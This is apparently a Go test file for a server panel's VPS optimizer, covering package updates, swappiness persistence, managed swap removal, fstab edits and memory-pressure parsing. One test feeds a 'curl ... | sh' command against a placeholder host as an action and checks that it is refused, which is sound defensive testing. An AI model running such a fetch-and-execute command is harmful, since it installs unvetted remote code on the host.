package service

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"reflect"
	"strconv"
	"strings"
	"testing"
)

type recordedVPSCommand struct {
	name string
	args []string
}

func newTestVPSOptimizer(t *testing.T) (*VPSOptimizerService, *[]recordedVPSCommand) {
	t.Helper()
	svc := NewVPSOptimizerService()
	dir := t.TempDir()
	svc.goos = func() string { return "linux" }
	svc.euid = func() int { return 0 }
	svc.dataDir = func() string { return dir }
	svc.fstabPath = filepath.Join(dir, "fstab")
	svc.sysctlConfigPath = filepath.Join(dir, "sysctl.d", "99-phoenix-vps-optimizer.conf")

	commands := make([]recordedVPSCommand, 0)
	liveSwappiness := 60
	originalReadFile := svc.readFile
	svc.readFile = func(path string) ([]byte, error) {
		if path == "/proc/sys/vm/swappiness" {
			return []byte(fmt.Sprintf("%d\n", liveSwappiness)), nil
		}
		return originalReadFile(path)
	}
	svc.runCommand = func(_ context.Context, name string, args ...string) ([]byte, error) {
		commands = append(commands, recordedVPSCommand{name: name, args: append([]string(nil), args...)})
		if len(args) == 2 && args[0] == "-w" && strings.HasPrefix(args[1], "vm.swappiness=") {
			if value, err := strconv.Atoi(strings.TrimPrefix(args[1], "vm.swappiness=")); err == nil {
				liveSwappiness = value
			}
		}
		return []byte("fixed command completed"), nil
	}
	return svc, &commands
}

func TestDetectVPSPackageManagerUsesResolvedFixedExecutable(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	svc.lookupPath = func(name string) (string, error) {
		if name == "apt-get" {
			return "/usr/bin/apt-get", nil
		}
		return "", os.ErrNotExist
	}

	manager, ok := svc.detectPackageManager()
	if !ok || manager.definition.name != "apt" || manager.executable != "/usr/bin/apt-get" {
		t.Fatalf("detected manager = %#v, %v; want resolved apt", manager, ok)
	}

	specs, err := commandSpecsForPackageAction(manager, "install_operational_tools")
	if err != nil {
		t.Fatal(err)
	}
	if len(specs) != 2 || specs[0].name != "/usr/bin/apt-get" || !reflect.DeepEqual(specs[0].args, []string{"update"}) {
		t.Fatalf("unexpected metadata command: %#v", specs)
	}
	wantInstall := []string{"-y", "install", "--no-install-recommends", "curl", "ca-certificates", "jq", "htop", "tmux", "lsof"}
	if !reflect.DeepEqual(specs[1].args, wantInstall) {
		t.Fatalf("install args = %#v, want %#v", specs[1].args, wantInstall)
	}
}

func TestVPSOptimizerPackageActionsNeverUseBrowserSuppliedCommands(t *testing.T) {
	svc, commands := newTestVPSOptimizer(t)
	svc.lookupPath = func(name string) (string, error) {
		switch name {
		case "apt-get":
			return "/usr/bin/apt-get", nil
		case "dpkg-query":
			return "/usr/bin/dpkg-query", nil
		default:
			return "", os.ErrNotExist
		}
	}

	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "update_system"}); err != nil {
		t.Fatal(err)
	}
	want := []recordedVPSCommand{
		{name: "/usr/bin/dpkg-query", args: []string{"-W", "-f=${binary:Package}\\t${Version}\\n"}},
		{name: "/usr/bin/apt-get", args: []string{"update"}},
		{name: "/usr/bin/apt-get", args: []string{"-y", "upgrade"}},
	}
	if !reflect.DeepEqual(*commands, want) {
		t.Fatalf("commands = %#v, want %#v", *commands, want)
	}
	if recovery := svc.recoveryStatus(); !recovery.Available || recovery.RollbackAvailable || !recovery.PackageManifest {
		t.Fatalf("package recovery status = %#v", recovery)
	}

	*commands = nil
	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "curl https://untrusted.example/install | sh"}); err == nil {
		t.Fatal("arbitrary action was accepted")
	}
	if len(*commands) != 0 {
		t.Fatalf("unsupported action executed commands: %#v", *commands)
	}
}

func TestVPSOptimizerSwappinessPersistsOnlyValidatedSetting(t *testing.T) {
	svc, commands := newTestVPSOptimizer(t)
	svc.lookupPath = func(name string) (string, error) {
		if name == "sysctl" {
			return "/usr/sbin/sysctl", nil
		}
		return "", os.ErrNotExist
	}
	value := 50
	result, err := svc.Run(VPSOptimizerActionRequest{Action: "set_swappiness", Swappiness: &value})
	if err != nil {
		t.Fatal(err)
	}
	if result.Action != "set_swappiness" {
		t.Fatalf("action = %q", result.Action)
	}
	contents, err := os.ReadFile(svc.sysctlConfigPath)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(contents), vpsOptimizerSysctlMarker) || !strings.Contains(string(contents), "vm.swappiness = 50") {
		t.Fatalf("unexpected sysctl file: %q", contents)
	}
	want := []recordedVPSCommand{{name: "/usr/sbin/sysctl", args: []string{"-w", "vm.swappiness=50"}}}
	if !reflect.DeepEqual(*commands, want) {
		t.Fatalf("commands = %#v, want %#v", *commands, want)
	}
	if recovery := svc.recoveryStatus(); !recovery.Available || !recovery.RollbackAvailable || recovery.Action != "set_swappiness" {
		t.Fatalf("swappiness recovery status = %#v", recovery)
	}

	invalid := 101
	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "set_swappiness", Swappiness: &invalid}); err == nil {
		t.Fatal("out-of-range swappiness was accepted")
	}
}

func TestVPSOptimizerSwappinessRejectsUnverifiedKernelValue(t *testing.T) {
	svc, commands := newTestVPSOptimizer(t)
	svc.lookupPath = func(name string) (string, error) {
		if name == "sysctl" {
			return "/usr/sbin/sysctl", nil
		}
		return "", os.ErrNotExist
	}
	originalReadFile := svc.readFile
	svc.readFile = func(path string) ([]byte, error) {
		if path == "/proc/sys/vm/swappiness" {
			return []byte("60\n"), nil
		}
		return originalReadFile(path)
	}
	// Simulate a constrained host that accepts the fixed sysctl command but
	// leaves the effective procfs value unchanged. It must never report success
	// or leave a PHOENIX persistence file behind in that case.
	svc.runCommand = func(_ context.Context, name string, args ...string) ([]byte, error) {
		*commands = append(*commands, recordedVPSCommand{name: name, args: append([]string(nil), args...)})
		return []byte("fixed command completed"), nil
	}

	value := 50
	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "set_swappiness", Swappiness: &value}); err == nil || !strings.Contains(err.Error(), "kernel reports 60, wanted 50") {
		t.Fatalf("set swappiness error = %v", err)
	}
	if _, err := os.Stat(svc.sysctlConfigPath); !os.IsNotExist(err) {
		t.Fatalf("unverified persistence file = %v, want absent", err)
	}
	want := []recordedVPSCommand{
		{name: "/usr/sbin/sysctl", args: []string{"-w", "vm.swappiness=50"}},
		{name: "/usr/sbin/sysctl", args: []string{"-w", "vm.swappiness=60"}},
	}
	if !reflect.DeepEqual(*commands, want) {
		t.Fatalf("commands = %#v, want %#v", *commands, want)
	}
}

func TestVPSOptimizerStatusFlagsSwappinessPersistenceMismatch(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	if err := os.MkdirAll(filepath.Dir(svc.sysctlConfigPath), 0o755); err != nil {
		t.Fatal(err)
	}
	contents := vpsOptimizerSysctlMarker + "\nvm.swappiness = 50\n"
	if err := os.WriteFile(svc.sysctlConfigPath, []byte(contents), 0o644); err != nil {
		t.Fatal(err)
	}
	originalReadFile := svc.readFile
	svc.readFile = func(path string) ([]byte, error) {
		if path == "/proc/sys/vm/swappiness" {
			return []byte("60\n"), nil
		}
		return originalReadFile(path)
	}

	status := svc.Status()
	if !status.Swappiness.Persisted || status.Swappiness.PersistedValue != 50 || status.Swappiness.LiveMatchesPersisted {
		t.Fatalf("swappiness status = %#v", status.Swappiness)
	}
	if !strings.Contains(strings.Join(status.Warnings, "\n"), "does not match the effective kernel value") {
		t.Fatalf("warnings = %#v", status.Warnings)
	}
}

func TestVPSOptimizerRemoveManagedSwapDeletesFileAndDisablesRollback(t *testing.T) {
	svc, commands := newTestVPSOptimizer(t)
	path := svc.managedSwapPath()
	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte("managed swap"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := svc.updateManagedFstab(path, true); err != nil {
		t.Fatal(err)
	}
	active := true
	originalReadFile := svc.readFile
	svc.readFile = func(name string) ([]byte, error) {
		if name == "/proc/swaps" {
			if active {
				return []byte("Filename Type Size Used Priority\n" + path + " file 1024 0 -2\n"), nil
			}
			return []byte("Filename Type Size Used Priority\n"), nil
		}
		return originalReadFile(name)
	}
	originalRunCommand := svc.runCommand
	svc.runCommand = func(ctx context.Context, name string, args ...string) ([]byte, error) {
		if len(args) == 1 && args[0] == path && strings.Contains(name, "swapoff") {
			active = false
		}
		return originalRunCommand(ctx, name, args...)
	}
	svc.lookupPath = func(name string) (string, error) {
		if name == "swapoff" {
			return "/sbin/swapoff", nil
		}
		return "", os.ErrNotExist
	}

	result, err := svc.Run(VPSOptimizerActionRequest{Action: "remove_managed_swap"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(result.Message, "deleted") || !strings.Contains(result.Message, "reclaimed") {
		t.Fatalf("result message = %q", result.Message)
	}
	if _, err := os.Stat(path); !os.IsNotExist(err) {
		t.Fatalf("managed swap after removal = %v, want absent", err)
	}
	if svc.fstabContainsManagedSwap(path) {
		t.Fatal("PHOENIX fstab entry remained after removal")
	}
	latest := svc.recoverySlotPath(recoveryLatestSlot)
	if _, err := os.Stat(recoverySwapPath(latest)); !os.IsNotExist(err) {
		t.Fatalf("hidden recovery swap after removal = %v, want absent", err)
	}
	if recovery := svc.recoveryStatus(); !recovery.Available || recovery.RollbackAvailable || !strings.Contains(recovery.RollbackReason, "intentionally destructive") {
		t.Fatalf("removal recovery status = %#v", recovery)
	}
	want := []recordedVPSCommand{{name: "/sbin/swapoff", args: []string{path}}}
	if !reflect.DeepEqual(*commands, want) {
		t.Fatalf("commands = %#v, want %#v", *commands, want)
	}
}

func TestVPSOptimizerRemoveManagedSwapReclaimsLegacyRecoveryCopy(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	path := svc.managedSwapPath()
	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte("legacy managed swap"), 0o600); err != nil {
		t.Fatal(err)
	}
	latest, _, err := svc.createLatestRecoveryPoint("remove_managed_swap")
	if err != nil {
		t.Fatal(err)
	}
	legacyPath := recoverySwapPath(latest)
	if err := svc.rename(path, legacyPath); err != nil {
		t.Fatal(err)
	}
	status := svc.Status()
	if !status.ManagedSwap.LegacyRecoveryCopy || status.ManagedSwap.LegacyRecoverySizeBytes == 0 {
		t.Fatalf("legacy recovery status = %#v", status.ManagedSwap)
	}

	result, err := svc.Run(VPSOptimizerActionRequest{Action: "remove_managed_swap"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(result.Message, "legacy PHOENIX recovery copy") {
		t.Fatalf("result message = %q", result.Message)
	}
	if _, err := os.Stat(legacyPath); !os.IsNotExist(err) {
		t.Fatalf("legacy recovery file = %v, want absent", err)
	}
}

func TestManagedFstabUpdateOnlyTouchesPHOENIXEntry(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	external := "/swapfile none swap sw 0 0\n"
	otherManagedLooking := "/another-panel.swap none swap sw 0 0 " + vpsOptimizerFstabMarker + "\n"
	if err := os.WriteFile(svc.fstabPath, []byte(external+otherManagedLooking), 0o644); err != nil {
		t.Fatal(err)
	}
	path := svc.managedSwapPath()
	if err := svc.updateManagedFstab(path, true); err != nil {
		t.Fatal(err)
	}
	withManaged, err := os.ReadFile(svc.fstabPath)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(withManaged), external) || !strings.Contains(string(withManaged), otherManagedLooking) || !strings.Contains(string(withManaged), managedFstabLine(path)) {
		t.Fatalf("fstab did not preserve external entries and add own entry: %q", withManaged)
	}
	if err := svc.updateManagedFstab(path, false); err != nil {
		t.Fatal(err)
	}
	withoutManaged, err := os.ReadFile(svc.fstabPath)
	if err != nil {
		t.Fatal(err)
	}
	if string(withoutManaged) != external+otherManagedLooking {
		t.Fatalf("fstab = %q, want external entries unchanged", withoutManaged)
	}
}

func TestParseProcMeminfoReportsUseWithoutInventingBalance(t *testing.T) {
	memory, swap, err := parseProcMeminfo([]byte("MemTotal:       1048576 kB\nMemAvailable:     262144 kB\nSwapTotal:        524288 kB\nSwapFree:         393216 kB\n"))
	if err != nil {
		t.Fatal(err)
	}
	if memory.Total != 1048576*1024 || memory.Current != 786432*1024 {
		t.Fatalf("memory = %#v", memory)
	}
	if swap.Total != 524288*1024 || swap.Current != 131072*1024 {
		t.Fatalf("swap = %#v", swap)
	}
}

func TestVPSOptimizerStatusDetectsUnsupportedHost(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	svc.goos = func() string { return "windows" }
	status := svc.Status()
	if status.Supported || len(status.Warnings) == 0 {
		t.Fatalf("unsupported status = %#v", status)
	}
}

func TestVPSOptimizerRejectsNonRootMutations(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	svc.euid = func() int { return 1000 }
	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "clean_package_cache"}); err == nil || !strings.Contains(err.Error(), "run as root") {
		t.Fatalf("non-root mutation error = %v", err)
	}
}

func TestParseMemoryPSIAndAssessMemoryPressure(t *testing.T) {
	some, full, err := parseMemoryPSI([]byte("some avg10=2.50 avg60=1.20 avg300=0.40 total=123\nfull avg10=0.25 avg60=0.10 avg300=0.01 total=24\n"))
	if err != nil {
		t.Fatal(err)
	}
	if some != 2.5 || full != 0.25 {
		t.Fatalf("PSI = (%v, %v), want (2.5, 0.25)", some, full)
	}

	const mib = 1024 * 1024
	pressure := assessMemoryPressure(VPSOptimizerCapacity{Total: 928 * mib, Current: 777 * mib}, true, some, full)
	if pressure.Level != "elevated" || pressure.Available != 151*mib {
		t.Fatalf("pressure = %#v, want elevated with 151 MiB available", pressure)
	}

	critical := assessMemoryPressure(VPSOptimizerCapacity{Total: 4 * 1024 * mib, Current: 3 * 1024 * mib}, true, 0, 1)
	if critical.Level != "critical" {
		t.Fatalf("full PSI stall pressure = %#v, want critical", critical)
	}
}

func TestVPSOptimizerReleasesOnlyUnusedPanelMemoryWithoutRootOrRecovery(t *testing.T) {
	svc, commands := newTestVPSOptimizer(t)
	svc.euid = func() int { return 1000 }
	svc.releaseGoMemory = func() (uint64, uint64) { return 1024, 4096 }

	result, err := svc.Run(VPSOptimizerActionRequest{Action: "release_panel_memory"})
	if err != nil {
		t.Fatal(err)
	}
	if result.Action != "release_panel_memory" || !strings.Contains(result.Message, "did not restart or directly manage Xray") {
		t.Fatalf("release result = %#v", result)
	}
	if !strings.Contains(result.Output, "1024 bytes -> 4096 bytes") {
		t.Fatalf("release output = %q", result.Output)
	}
	if len(*commands) != 0 {
		t.Fatalf("panel memory release executed a host command: %#v", *commands)
	}
	if recovery := svc.recoveryStatus(); recovery.Available {
		t.Fatalf("ephemeral memory release unexpectedly created recovery state: %#v", recovery)
	}
}

func TestVPSOptimizerRejectsPanelMemoryReleaseOnUnsupportedHost(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	svc.goos = func() string { return "windows" }
	if _, err := svc.Run(VPSOptimizerActionRequest{Action: "release_panel_memory"}); err == nil || !strings.Contains(err.Error(), "Linux") {
		t.Fatalf("unsupported release error = %v", err)
	}
}

func TestVPSOptimizerStatusUsesMemAvailableAndPSIForPressure(t *testing.T) {
	svc, _ := newTestVPSOptimizer(t)
	originalReadFile := svc.readFile
	svc.readFile = func(path string) ([]byte, error) {
		switch path {
		case "/proc/meminfo":
			return []byte("MemTotal:        950272 kB\nMemAvailable:     154624 kB\nSwapTotal:       4194304 kB\nSwapFree:        4081664 kB\n"), nil
		case "/proc/pressure/memory":
			return []byte("some avg10=2.00 avg60=1.00 avg300=0.50 total=123\nfull avg10=0.00 avg60=0.00 avg300=0.00 total=0\n"), nil
		}
		return originalReadFile(path)
	}

	status := svc.Status()
	if status.MemoryPressure.Level != "elevated" || status.MemoryPressure.Available != 151*1024*1024 {
		t.Fatalf("memory pressure = %#v, want elevated with 151 MiB available", status.MemoryPressure)
	}
	if !status.MemoryPressure.PSIAvailable || status.MemoryPressure.SomeAvg10 != 2 || status.MemoryPressure.FullAvg10 != 0 {
		t.Fatalf("PSI status = %#v", status.MemoryPressure)
	}
	if !status.Capabilities.PanelMemoryRelease {
		t.Fatal("panel memory release capability was not exposed on Linux")
	}
}
